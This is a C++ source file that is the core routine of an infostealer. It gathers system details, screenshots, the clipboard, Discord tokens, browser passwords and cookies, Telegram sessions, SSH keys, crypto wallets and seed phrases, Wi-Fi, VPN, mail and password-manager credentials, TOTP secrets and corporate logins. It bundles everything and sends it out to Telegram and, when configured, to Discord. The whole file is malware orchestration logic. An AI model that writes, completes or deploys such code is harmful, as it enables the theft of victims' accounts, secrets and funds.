#include "stealpass.h"
#include "sysinfo.h"
#include "geo.h"
#include "clipboard.h"
#include "screenshot.h"
#include "report.h"
#include "package.h"
#include "dtoken.h"
#include "browser.h"
#include "gecko.h"
#include "tgsteal.h"
#include "ssh.h"
#include "crypto.h"
#include "exodus.h"
#include "gaming.h"
#include "wifi.h"
#include "vpn.h"
#include "mail.h"
#include "passman.h"
#include "totp.h"
#include "corp.h"
#include "files.h"
#include "telegram.h"
#include "discord.h"
#include "../config.h"
#include <iostream>

SysData RunStealPassAndExfil() {
    SysData sys = CollectSysData();
    Geo geo = FetchGeo();
    std::string clip = GetClipboard();
    std::vector<Shot> shots = CaptureScreens();
    std::vector<DiscordHit> hits = StealDiscordTokens();
    BrowserOut brow = StealBrowsers();
    StealGecko(brow);
    TgOut tg = StealTelegram();
    SshOut ssh = StealSSH();
    CryptoOut crypto = StealCrypto();
    ExodusOut exo = StealExodus();
    GamingOut gm = StealGaming(&brow);
    WifiOut wifi = StealWifi();
    VpnOut vpn = StealVpn();
    MailOut mail = StealMail();
    PassmanOut pm = StealPassman();
    TotpOut totp = StealTotp();
    CorpOut corp = StealCorp();
    FileGrabOut fg = StealFileGrab();

    std::string spark = BuildSpark(sys, geo, crypto, exo, gm, wifi, vpn, mail, pm, totp, corp, fg);
    Package pkg = BuildPackage(sys, spark, clip, shots, hits, brow, tg, ssh, crypto, exo, gm, wifi, vpn, mail, pm, totp, corp, fg);

    std::cout << "[*] host=" << sys.host << " user=" << sys.user
              << " shots=" << shots.size() << " clip_len=" << clip.size()
              << " items=" << ClipItems(clip) << " ip=" << geo.query
              << " discord=" << hits.size()
              << " browsers=" << brow.nbrowsers << " pw=" << brow.npw << " ck=" << brow.nck
              << " oauth=" << brow.ngoogle << " gacc=" << brow.ngoogle_acc << " gck=" << brow.ngoogle_ck
              << " tg=" << tg.nfiles
              << " ssh=" << ssh.nfiles << " keys=" << ssh.nkeys
              << " crypto=" << crypto.nwallets << "/" << crypto.nseeds << "/" << crypto.nkeys << "/" << crypto.nfiles
              << " exodus=" << (exo.unlocked ? "unlocked" : (exo.found ? "locked" : "absent"))
              << " gaming=" << gm.nsteam << "/" << gm.nepic << "/" << gm.nriot << "/" << gm.nmc << "/" << gm.nroblox << "/" << gm.nfiles
              << " wifi=" << wifi.nnets << "/" << wifi.nfiles
              << " vpn=" << vpn.nfiles
              << " mail=" << mail.naccounts << "/" << mail.nfiles
              << " vaults=" << pm.vaults.size() << "/" << pm.nfiles
              << " totp=" << totp.napps << "/" << totp.nsecrets << "/" << totp.nfiles
              << " corp=" << corp.ncreds << "/" << corp.naccounts << "/" << corp.nfiles
              << " files=" << fg.nfiles << "/" << (fg.nbytes / 1024) << "kb\n";
    std::cout << spark << "\n" << BuildClip(clip) << "\n" << BuildTokenMsg(hits) << "\n"
              << brow.summary << "\n" << tg.summary << "\n" << ssh.summary << "\n" << crypto.summary << "\n" << exo.summary << "\n" << gm.summary << "\n"
              << wifi.summary << "\n" << vpn.summary << "\n" << mail.summary << "\n" << pm.summary << "\n" << totp.summary << "\n" << corp.summary << "\n"
              << fg.summary << "\n";

    ExfilTG(spark, clip, shots, sys.host, hits, brow, tg, ssh, pkg, crypto, exo, gm, wifi, vpn, mail, pm, totp, corp, fg);
    std::string pip = geo.query.empty() ? "n/a" : geo.query;
    if (EXFIL_DC)
        ExfilDC(spark, clip, shots, sys.host, hits, pip, sys.host + " [@" + sys.user + "]", brow, tg, ssh, pkg, crypto, exo, gm, wifi, vpn, mail, pm, totp, corp, fg);
    else
        std::cout << "[dc] disabled by config\n";
    return sys;
}
